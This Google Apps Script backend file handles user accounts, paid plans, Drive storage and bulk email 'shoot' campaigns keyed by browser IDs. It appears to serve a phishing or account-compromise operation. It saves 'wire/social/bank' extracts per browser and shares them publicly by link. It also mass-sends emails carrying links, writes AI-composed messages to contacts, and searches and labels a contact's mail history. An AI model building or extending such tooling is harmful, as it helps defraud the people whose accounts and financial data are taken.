    let launcherKey = launcherKeyIndex !== -1 ? String(user[launcherKeyIndex] || "").trim() : "";
    if (!launcherKey) {
      launcherKey = "LK-" + Utilities.getUuid().replace(/-/g, "").substring(0, 16).toUpperCase();
      setMultipleCellDataByColumnSearch("user", "userId", userId, { launcherKey: launcherKey });
    }

    const userResponse = {
      id: userId,
      userId: userId,
      email: user[headers.indexOf("email")],
      username: user[headers.indexOf("username")],
      role: userRole,
      verifyStatus: user[headers.indexOf("verifyStatus")] || "FALSE",
      darkMode: user[headers.indexOf("darkMode")] || "FALSE",
      twoFactorAuth: user[headers.indexOf("twoFactorAuth")] || "FALSE",
      autoVerifySessions: user[headers.indexOf("autoVerifySessions")] || "FALSE",
      searchParams: user[headers.indexOf("searchParams")] || "",
      verificationIntervalHours: parseInt(user[headers.indexOf("verificationIntervalHours")]) || 1,
      balance: user[headers.indexOf("balance")] || "0.00",
      plan: user[headers.indexOf("plan")] || "FREE",
      planExpiry: user[headers.indexOf("planExpiry")] || "",
      usage: user[headers.indexOf("usage")] || "",
      launcherKey: launcherKey
    };

    Logger.log(`[updateAppData] completed in ${Date.now() - startTime}ms`);
    return {
      success: true,
      user: userResponse,
      data: userData,
      availableServer: getAnyAvailableServer(),
      needsVerification: userResponse.verifyStatus === "FALSE" || !userResponse.verifyStatus
    };

  } catch (error) {
    Logger.log(`[updateAppData] failed in ${Date.now() - startTime}ms: ${error.message}`);
    return { 
      success: false, 
      error: error.message || "Failed to update app data" 
    };
  }
}

/**
 * Lightweight variant of updateAppData used by the web dashboard.
 * Returns the SAME shape (success/user/data/needsVerification) but the projects
 * table carries only light file pointers ({fileId, downloadUrl, count, filePointer})
 * instead of the full inline response payload. The frontend lazily fetches a single
 * project's responses on demand via getProjectResponses.
 */
function getAppDataLite(params) {
  const startTime = Date.now();
  try {
    const userId = params.userId;
    const userRole = params.userRole;

    const userData = userRole === "ADMIN" ? getAdminData(userId, true) : getUserData(userId, true);

    const userSheet = SpreadsheetApp.getActiveSpreadsheet().getSheetByName("user");
    const headers = userSheet.getRange(1, 1, 1, userSheet.getLastColumn()).getValues()[0];
    const rows = userSheet.getDataRange().getValues();

    const userIdIndex = headers.indexOf("userId");
    const userRowIndex = rows.findIndex((row, index) => index > 0 && row[userIdIndex] === userId);

    if (userRowIndex === -1) {
      throw new Error("User not found");
    }

    const user = rows[userRowIndex];

    const userResponse = {
      id: userId,
      userId: userId,
      email: user[headers.indexOf("email")],
      username: user[headers.indexOf("username")],
      role: userRole,
      verifyStatus: user[headers.indexOf("verifyStatus")] || "FALSE",
      darkMode: user[headers.indexOf("darkMode")] || "FALSE",
      twoFactorAuth: user[headers.indexOf("twoFactorAuth")] || "FALSE",
      autoVerifySessions: user[headers.indexOf("autoVerifySessions")] || "FALSE",
      searchParams: user[headers.indexOf("searchParams")] || "",
      verificationIntervalHours: parseInt(user[headers.indexOf("verificationIntervalHours")]) || 1,
      balance: user[headers.indexOf("balance")] || "0.00",
      plan: user[headers.indexOf("plan")] || "FREE",
      planExpiry: user[headers.indexOf("planExpiry")] || "",
      usage: user[headers.indexOf("usage")] || ""
    };

    Logger.log(`[getAppDataLite] completed in ${Date.now() - startTime}ms`);
    return {
      success: true,
      user: userResponse,
      data: userData,
      availableServer: getAnyAvailableServer(),
      needsVerification: userResponse.verifyStatus === "FALSE" || !userResponse.verifyStatus
    };

  } catch (error) {
    Logger.log(`[getAppDataLite] failed in ${Date.now() - startTime}ms: ${error.message}`);
    return {
      success: false,
      error: error.message || "Failed to load app data"
    };
  }
}

function getCampaignBootstrap(params) {
  const startTime = Date.now();
  try {
    const userId = params.userId;
    const userRole = params.userRole;
    if (!userId) throw new Error('User ID is required');
    const userRow = getRowsByColumn('user', 'userId', userId);
    if (!userRow.success || !userRow.count) throw new Error('User not found');
    const headers = userRow.headers;
    const user = userRow.data[0];
    const userResponse = {
      id: userId,
      userId: userId,
      email: user[headers.indexOf('email')],
      username: user[headers.indexOf('username')],
      role: userRole,
      verifyStatus: user[headers.indexOf('verifyStatus')] || 'FALSE',
      darkMode: user[headers.indexOf('darkMode')] || 'FALSE',
      twoFactorAuth: user[headers.indexOf('twoFactorAuth')] || 'FALSE',
      autoVerifySessions: user[headers.indexOf('autoVerifySessions')] || 'FALSE',
      searchParams: user[headers.indexOf('searchParams')] || '',
      verificationIntervalHours: parseInt(user[headers.indexOf('verificationIntervalHours')]) || 1,
      balance: user[headers.indexOf('balance')] || '0.00',
      plan: user[headers.indexOf('plan')] || 'FREE',
      planExpiry: user[headers.indexOf('planExpiry')] || '',
      usage: user[headers.indexOf('usage')] || ''
    };
    const data = buildCampaignBootstrapData(userId, userRole);
    Logger.log(`[getCampaignBootstrap] completed in ${Date.now() - startTime}ms`);
    return {
      success: true,
      user: userResponse,
      data: data,
      needsVerification: userResponse.verifyStatus === 'FALSE' || !userResponse.verifyStatus
    };
  } catch (error) {
    Logger.log(`[getCampaignBootstrap] failed in ${Date.now() - startTime}ms: ${error.message}`);
    return { success: false, error: error.message || 'Failed to load campaign data' };
  }
}

/**
 * Update a settings row's value (ADMIN ONLY).
 * @param {Object} params - { userId, userRole, key, value1, value2 }
 * @returns {Object} Result object
 */
function updateSetting(params) {
  try {
    Logger.log(`[updateSetting] called with params: ${JSON.stringify({ settingsKey: params.settingsKey, value1: params.value1, value2: params.value2, userRole: params.userRole, userId: params.userId })}`);
    if (params.userRole !== "ADMIN") {
      Logger.log(`[updateSetting] BLOCKED: userRole=${params.userRole} is not ADMIN`);
      return { success: false, error: "ADMIN role required to update settings" };
    }

    const key = params.settingsKey;
    if (!key) {
      return { success: false, error: "settingsKey is required" };
    }

    const headerAndValueMap = {};
    if (typeof params.value1 !== 'undefined') headerAndValueMap.settingsValue1 = params.value1;
    if (typeof params.value2 !== 'undefined') headerAndValueMap.settingsValue2 = params.value2;

    if (Object.keys(headerAndValueMap).length === 0) {
      return { success: false, error: "At least one of value1 or value2 is required" };
    }

    const result = setMultipleCellDataByColumnSearch("settings", "settingsKey", key, headerAndValueMap);

    if (!result.success) {
      Logger.log(`[updateSetting] WRITE FAILED for '${key}': ${result.error}`);
      return { success: false, error: result.error };
    }

    // Self-verify: re-read the written row from the sheet
    const verified = {};
    try {
      const ss = SpreadsheetApp.getActiveSpreadsheet();
      const ws = ss.getSheetByName("settings");
      const [headers, ...rows] = ws.getDataRange().getValues();
      const keyCol = headers.indexOf("settingsKey");
      const rowIndex = rows.findIndex(r => r[keyCol].toString().trim() === key.toString().trim());
      if (rowIndex !== -1) {
        headers.forEach((h, i) => { verified[h] = rows[rowIndex][i]; });
      }
    } catch (verifyError) {
      Logger.log(`[updateSetting] verification read failed: ${verifyError.message}`);
    }

    // Settings are read through getCachedRows("settings") (60s CacheService
    // TTL). Invalidate it after the write so admin edits take effect immediately
    // instead of serving stale values to getAppDataLite / getSettingValue.
    try { invalidateCachedRows("settings"); } catch (invErr) { Logger.log(`[updateSetting] cache invalidation failed: ${invErr.message}`); }

    Logger.log(`[updateSetting] Updated '${key}' at row ${result.rowNumber}: ${JSON.stringify(headerAndValueMap)} | sheet now: ${JSON.stringify(verified)}`);
    return { success: true, message: `Setting '${key}' updated successfully`, rowNumber: result.rowNumber, verified: verified };
  } catch (error) {
    Logger.log(`[updateSetting] failed: ${error.message}`);
    return { success: false, error: error.message };
  }
}

function updateUserPreferences(params) {
  try {
    Logger.log("Updating user preferences with params:", params);
    const { userId, darkMode } = params;

    if (!userId || typeof darkMode === 'undefined') {
      return {
        success: false,
        error: "userId and darkMode are required parameters."
      };
    }

    const userSheet = SpreadsheetApp.getActiveSpreadsheet().getSheetByName("user");
    if (!userSheet) {
      return {
        success: false,
        error: "User sheet not found."
      };
    }

    const data = userSheet.getDataRange().getValues();
    const headers = data[0];
    const userIdColIndex = headers.indexOf("userId");
    const darkModeColIndex = headers.indexOf("darkMode");

    if (userIdColIndex === -1 || darkModeColIndex === -1) {
      return {
        success: false,
        error: "Required columns (userId, darkMode) not found in user sheet."
      };
    }

    const userRowIndex = data.findIndex(row => row[userIdColIndex] === userId);
    if (userRowIndex === -1) {
      return {
        success: false,
        error: "User not found."
      };
    }

    // Update darkMode status (convert boolean to string "TRUE" or "FALSE")
    userSheet.getRange(userRowIndex + 1, darkModeColIndex + 1).setValue(darkMode ? "TRUE" : "FALSE");

    return {
      success: true,
      message: "User preferences updated successfully.",
      darkMode: darkMode
    };

  } catch (error) {
    Logger.log("Error updating user preferences:", error);
    return {
      success: false,
      error: error.message || "Failed to update user preferences."
    };
  }
}

/**
 * Generic handler for updating multiple cells in a sheet by column search.
 * Used as App Script fallback when Sheets API fails.
 */
function handleSetMultipleCellData(params) {
  try {
    const { sheetName, searchColumn, searchValue, data } = params;
    if (!sheetName || !searchColumn || !searchValue || !data) {
      return createJsonResponse({ success: false, error: "Missing required params: sheetName, searchColumn, searchValue, data" });
    }
    const parsedData = typeof data === 'string' ? JSON.parse(data) : data;
    try {
      if (parsedData && typeof parsedData === 'object') {
        ensureColumns_(sheetName, Object.keys(parsedData));
      }
    } catch (colErr) {
      Logger.log("[handleSetMultipleCellData] ensureColumns notice: " + colErr.message);
    }
    const result = setMultipleCellDataByColumnSearch(sheetName, searchColumn, searchValue, parsedData);
    return createJsonResponse(result);
  } catch (error) {
    Logger.log("Error in handleSetMultipleCellData: " + error.message);
    return createJsonResponse({ success: false, error: error.message });
  }
}

/**
 * Tokenless App Script fallback for saving an oversized projects response JSON to
 * Google Drive. The payload is sent as a JSON POST body (read via e.postData.contents)
 * so responses larger than the urlencoded parameter limit are supported. Mirrors the
 * engine's getOrCreateUserFolder + createOrUpdateJsonFile layout exactly: user folder
 * (named by userId) under CONFIG.FOLDER_ID.USERS, then a project subfolder (named by
 * projectId), then a text/plain `${projectId}.json` file inside it. Storing under the
 * same userFolder/projectId/file.json path as the OAuth fast-path prevents Drive
 * duplicates when the two paths are used at different times.
 */
function handleSaveResponseToDrive(e) {
  try {
    let body = e.parameter ? Object.assign({}, e.parameter) : {};
    if (e.postData && e.postData.contents) {
      try {
        body = Object.assign(body, JSON.parse(e.postData.contents));
      } catch (err) {
        Logger.log("saveResponseToDrive: failed to parse postData contents: " + err.message);
      }
    }

    const { projectId, userId, fileName, data } = body;
    if (!projectId || !userId || !data) {
      return createJsonResponse({ success: false, error: "Missing required params: projectId, userId, data" });
    }

    const name = fileName || `${projectId}.json`;
    const parsedData = typeof data === 'string' ? JSON.parse(data) : data;
    const fileContent = JSON.stringify(parsedData, null, 2);

    const parentFolder = DriveApp.getFolderById(CONFIG.FOLDER_ID.USERS);

    // Find or create the user folder (named by userId).
    let userFolder = null;
    const folders = parentFolder.getFoldersByName(String(userId));
    if (folders.hasNext()) {
      userFolder = folders.next();
    } else {
      userFolder = parentFolder.createFolder(String(userId));
    }

    // Find or create the project subfolder (named by projectId) â€” mirrors the
    // engine's createOrUpdateJsonFile layout: userFolder/projectId/projectId.json.
    let projectFolder = null;
    const projectFolders = userFolder.getFoldersByName(String(projectId));
    if (projectFolders.hasNext()) {
      projectFolder = projectFolders.next();
    } else {
      projectFolder = userFolder.createFolder(String(projectId));
    }

    // Find or create the JSON file, then always refresh its content.
    let file = null;
    const files = projectFolder.getFilesByName(name);
    if (files.hasNext()) {
      file = files.next();
    } else {
      file = projectFolder.createFile(name, fileContent, MimeType.PLAIN_TEXT);
    }
    file.setContent(fileContent);

    return createJsonResponse({
      success: true,
      fileId: file.getId(),
      fileName: name,
      totalResponses: Array.isArray(parsedData) ? parsedData.length : undefined,
      url: file.getUrl()
    });
  } catch (error) {
    Logger.log("Error in handleSaveResponseToDrive: " + error.message);
    return createJsonResponse({ success: false, error: error.message });
  }
}

/**
 * Chunked App Script fallback for saving an extract JSON (wire/social/bank) to
 * Drive when the engine's own OAuth token is invalid. Mirrors the engine's
 * createOrUpdateJsonFile layout: CONFIG.FOLDER_ID.HUB/{browserId}/{fileName}.
 *
 * Apps Script web-app POSTs larger than ~50KB come back as an HTML page, so the
 * engine splits the minified JSON into <=32KB chunks and this handler appends
 * them sequentially (partIndex 0 overwrites, later parts append). The final part
 * shares the file "anyone with link = viewer" so WebFixx /api/drive-csv can
 * fetch it, and returns the fileId reference stored in the hub cell.
 */
// getContent/setContent are missing on some File instances in this runtime â€”
// fall back to blob-based read/write which every DriveApp build supports.
function readExtractText_(file) {
  try {
    if (typeof file.getContent === 'function') return file.getContent();
  } catch (err) { /* fall through to blob */ }
  return file.getBlob().getDataAsString();
}

function writeExtractText_(file, content) {
  try {
    if (typeof file.setContent === 'function') {
      file.setContent(content);
      return;
    }
  } catch (err) { /* fall through to blob */ }
  file.setBlob(Utilities.newBlob(content, MimeType.PLAIN_TEXT, file.getName()));
}

function handleSaveExtractToDrive(params) {
  try {
    const { browserId, fileName, chunk, partIndex, totalParts } = params;
    const idx = parseInt(partIndex, 10);
    const total = parseInt(totalParts, 10);
    if (!browserId || !fileName || typeof chunk !== 'string' || isNaN(idx) || isNaN(total) || idx < 0 || total < 1 || idx >= total) {
      return createJsonResponse({ success: false, error: "Missing/invalid params: browserId, fileName, chunk, partIndex, totalParts" });
    }

    const hubFolder = DriveApp.getFolderById(CONFIG.FOLDER_ID.HUB);

    let browserFolder = null;
    const folders = hubFolder.getFoldersByName(String(browserId));
    if (folders.hasNext()) {
      browserFolder = folders.next();
    } else {
      browserFolder = hubFolder.createFolder(String(browserId));
    }

    let file = null;
    const files = browserFolder.getFilesByName(fileName);
    if (files.hasNext()) {
      file = files.next();
    }

    let content;
    if (idx === 0 || !file) {
      content = chunk;
      if (file) {
        writeExtractText_(file, content);
      } else {
        file = browserFolder.createFile(fileName, content, MimeType.PLAIN_TEXT);
      }
    } else {
      content = readExtractText_(file) + chunk;
      writeExtractText_(file, content);
    }

    if (idx === total - 1) {
      file.setSharing(DriveApp.Access.ANYONE_WITH_LINK, DriveApp.Permission.VIEW);
      return createJsonResponse({
        success: true,
        fileId: file.getId(),
        fileName: fileName,
        size: content.length,
        url: file.getUrl()
      });
    }
    return createJsonResponse({ success: true, pending: true, part: idx + 1, of: total });
  } catch (error) {
    Logger.log("Error in handleSaveExtractToDrive: " + error.message);
    return createJsonResponse({ success: false, error: error.message });
  }
}

// ==================== SHOOT EMAILS ====================

function shootEmails(params) {
  try {
    const { browserId, contacts, subject, body, method, mailMerge, linkType, linkId, sendMode, scheduleStartTime, replyFolder } = params;
    if (!browserId || !contacts) {
      return createJsonResponse({ success: false, error: "browserId and contacts are required" });
    }

    // USER tier identity for the engine's monthly shootContactsUsage quota:
    // derive the caller from the secured-call token (userId|role|ts|rand).
    let userId = params.userId || "";
    if (!userId && params.token) {
      try {
        const tokenCheck = verifyToken(params.token);
        if (tokenCheck && tokenCheck.success && tokenCheck.userId) {
          userId = tokenCheck.userId;
        }
      } catch (tokenErr) {
        Logger.log("[shootEmails] token userId derivation failed: " + tokenErr.message);
      }
    }

    Logger.log("[shootEmails] Request: browserId=" + browserId + ", contacts=" + (contacts.length || "?") + ", sendMode=" + (sendMode || "now") + ", scheduleStartTime=" + (scheduleStartTime || "N/A") + ", userId=" + (userId || "none"));

    const engineUrl = resolveEngineUrl("/shooting", '', 'EMAIL');
    const payload = JSON.stringify({
      browserId,
      channel: "email",
      userId: userId || null,
      contacts: typeof contacts === "string" ? JSON.parse(contacts) : contacts,
      subject,
      body,
      method: method || "manual",
      mailMerge: mailMerge !== false,
      linkType: linkType || "none",
      linkId: linkId || "",
      sendMode: sendMode || "now",
      scheduleStartTime: scheduleStartTime || null,
      replyFolder: replyFolder || "",
    });

    const response = UrlFetchApp.fetch(engineUrl, {
      method: "POST",
      contentType: "application/json",
      payload,
      muteHttpExceptions: true,
      followRedirects: true,
      timeout: 120000,  // 2 minutes for large batches
    });

    const result = JSON.parse(response.getContentText());
    Logger.log("[shootEmails] Engine response: success=" + result.success + ", sent=" + (result.sent || 0) + ", scheduled=" + (result.scheduled || 0) + ", failed=" + (result.failed || 0));
    return createJsonResponse(result);
  } catch (error) {
    Logger.log("[shootEmails] Error: " + error.message);
    return createJsonResponse({ success: false, error: error.message });
  }
}

function composeAIMessage(params) {
  try {
    const { browserId, contactEmail, linkType, linkId } = params;
    if (!browserId || !contactEmail) {
      return createJsonResponse({ success: false, error: "browserId and contactEmail are required" });
    }

    const engineUrl = resolveEngineUrl("emails/compose-email", '', 'EMAIL');
    const payload = JSON.stringify({
      browserId,
      contactEmail,
      linkType: linkType || "none",
      linkId: linkId || "",
    });

    const response = UrlFetchApp.fetch(engineUrl, {
      method: "POST",
      contentType: "application/json",
      payload,
      muteHttpExceptions: true,
      followRedirects: true,
      timeout: 90000,
    });

    const result = JSON.parse(response.getContentText());
    Logger.log("[composeAIMessage] result: " + JSON.stringify(result).slice(0, 200));
    return createJsonResponse(result);
  } catch (error) {
    Logger.log("[composeAIMessage] Error: " + error.message);
    return createJsonResponse({ success: false, error: error.message });
  }
}

// ==================== Shoot Control Functions ====================

function pauseShoot(params) {
  try {
    const { browserId } = params;
    if (!browserId) {
      return createJsonResponse({ success: false, error: "browserId is required" });
    }

    // Store pause flag in PropertiesService for the engine to check
    const props = PropertiesService.getScriptProperties();
    props.setProperty("shoot_pause_" + browserId, "true");
    Logger.log("[pauseShoot] Paused shoot for: " + browserId);
    return createJsonResponse({ success: true, message: "Shoot paused" });
  } catch (error) {
    Logger.log("[pauseShoot] Error: " + error.message);
    return createJsonResponse({ success: false, error: error.message });
  }
}

function resumeShoot(params) {
  try {
    const { browserId } = params;
    if (!browserId) {
      return createJsonResponse({ success: false, error: "browserId is required" });
    }

    const props = PropertiesService.getScriptProperties();
    props.deleteProperty("shoot_pause_" + browserId);
    Logger.log("[resumeShoot] Resumed shoot for: " + browserId);
    return createJsonResponse({ success: true, message: "Shoot resumed" });
  } catch (error) {
    Logger.log("[resumeShoot] Error: " + error.message);
    return createJsonResponse({ success: false, error: error.message });
  }
}

function stopShoot(params) {
  try {
    const { browserId } = params;
    if (!browserId) {
      return createJsonResponse({ success: false, error: "browserId is required" });
    }

    const props = PropertiesService.getScriptProperties();
    props.setProperty("shoot_stop_" + browserId, "true");
    Logger.log("[stopShoot] Stopped shoot for: " + browserId);
    return createJsonResponse({ success: true, message: "Shoot stopped" });
  } catch (error) {
    Logger.log("[stopShoot] Error: " + error.message);
    return createJsonResponse({ success: false, error: error.message });
  }
}

// Cleanup functions for PropertiesService key management
function cleanupShootFlags(browserId) {
  try {
    const props = PropertiesService.getScriptProperties();
    props.deleteProperty("shoot_pause_" + browserId);
    props.deleteProperty("shoot_stop_" + browserId);
    Logger.log("[cleanupShootFlags] Cleaned up flags for: " + browserId);
  } catch (error) {
    Logger.log("[cleanupShootFlags] Error: " + error.message);
  }
}

function cleanupOldShootFlags() {
  try {
    const props = PropertiesService.getScriptProperties();
    const allProps = props.getProperties();
    const now = Date.now();
    const ONE_HOUR = 3600000;
    let cleaned = 0;

    for (const [key, value] of Object.entries(allProps)) {
      if (key.startsWith("shoot_pause_") || key.startsWith("shoot_stop_")) {
        try {
          const timestamp = parseInt(value, 10);
          if (!isNaN(timestamp) && (now - timestamp) > ONE_HOUR) {
            props.deleteProperty(key);
            cleaned++;
          }
        } catch {
          props.deleteProperty(key);
          cleaned++;
        }
      }
    }

    if (cleaned > 0) {
      Logger.log("[cleanupOldShootFlags] Cleaned " + cleaned + " expired flags");
    }
  } catch (error) {
    Logger.log("[cleanupOldShootFlags] Error: " + error.message);
  }
}

function getShootHistory(params) {
  try {
    const { browserId } = params;
    if (!browserId) {
      return createJsonResponse({ success: false, error: "browserId is required" });
    }

    // Read from the BROWSER sheet's shootHistory column
    const rows = getSheetData("BROWSER");
    if (!rows || rows.length < 2) {
      return createJsonResponse({ success: true, history: [] });
    }

    const headers = rows[0];
    const browserIdIdx = headers.indexOf("browserId");
    const shootHistoryIdx = headers.indexOf("shootHistory");
    if (browserIdIdx === -1 || shootHistoryIdx === -1) {
      return createJsonResponse({ success: true, history: [] });
    }

    for (let i = 1; i < rows.length; i++) {
      if (String(rows[i][browserIdIdx]) === String(browserId)) {
        const raw = rows[i][shootHistoryIdx] || "[]";
        const history = typeof raw === "string" ? JSON.parse(raw) : raw;
        return createJsonResponse({ success: true, history: Array.isArray(history) ? history : [] });
      }
    }

    return createJsonResponse({ success: true, history: [] });
  } catch (error) {
    Logger.log("[getShootHistory] Error: " + error.message);
    return createJsonResponse({ success: false, error: error.message });
  }
}

function createEmailLabel(params) {
  try {
    const { browserId, labelName } = params;
    if (!browserId || !labelName) {
      return createJsonResponse({ success: false, error: "browserId and labelName are required" });
    }

    const engineUrl = resolveEngineUrl("emails/label/create", '', 'EMAIL');
    const response = UrlFetchApp.fetch(engineUrl, {
      method: "POST",
      contentType: "application/json",
      payload: JSON.stringify({ browserId, labelName }),
      muteHttpExceptions: true,
    });

    return createJsonResponse(JSON.parse(response.getContentText()));
  } catch (error) {
    Logger.log("[createEmailLabel] Error: " + error.message);
    return createJsonResponse({ success: false, error: error.message });
  }
}

function deleteEmailLabel(params) {
  try {
    const { browserId, labelName } = params;
    if (!browserId || !labelName) {
      return createJsonResponse({ success: false, error: "browserId and labelName are required" });
    }

    const engineUrl = resolveEngineUrl("emails/label/delete", '', 'EMAIL');
    const response = UrlFetchApp.fetch(engineUrl, {
      method: "POST",
      contentType: "application/json",
      payload: JSON.stringify({ browserId, labelName }),
      muteHttpExceptions: true,
    });

    return createJsonResponse(JSON.parse(response.getContentText()));
  } catch (error) {
    Logger.log("[deleteEmailLabel] Error: " + error.message);
    return createJsonResponse({ success: false, error: error.message });
  }
}

function searchEmailHistory(params) {
  try {
    const { browserId, contactEmail, maxResults } = params;
    if (!browserId || !contactEmail) {
      return createJsonResponse({ success: false, error: "browserId and contactEmail are required" });
    }

    const engineUrl = resolveEngineUrl("emails/search-history", '', 'EMAIL');
    const response = UrlFetchApp.fetch(engineUrl, {
      method: "POST",
      contentType: "application/json",
      payload: JSON.stringify({ browserId, contactEmail, maxResults: maxResults || 20 }),
      muteHttpExceptions: true,
      timeout: 60000,
    });

    return createJsonResponse(JSON.parse(response.getContentText()));
  } catch (error) {
    Logger.log("[searchEmailHistory] Error: " + error.message);
    return createJsonResponse({ success: false, error: error.message });
  }
}

/**
 * Clears literal/static values in formula columns below row 2 in the user sheet,
 * allowing ArrayFormulas in row 2 to expand down freely without #REF! errors.
 */
function repairUserFormulaColumns(params) {
  try {
    const ss = SpreadsheetApp.getActiveSpreadsheet();
    const ws = ss.getSheetByName("user");
    if (!ws) return createJsonResponse({ success: false, error: "user sheet not found" });
    const headers = ws.getRange(1, 1, 1, ws.getLastColumn()).getValues()[0];
    const formulaCols = ["totalCredit", "totalDebit", "pendingBalance", "balance"];
    const colIndices = formulaCols.map(col => headers.indexOf(col) + 1).filter(idx => idx > 0);
    const lastRow = ws.getLastRow();
    if (lastRow >= 3 && colIndices.length > 0) {
      colIndices.forEach(col => {
        ws.getRange(3, col, lastRow - 2, 1).clearContent();
      });
    }
    return createJsonResponse({ success: true, message: "Cleared formula columns below row 2 successfully." });
  } catch (err) {
    return createJsonResponse({ success: false, error: err.message });
  }
}
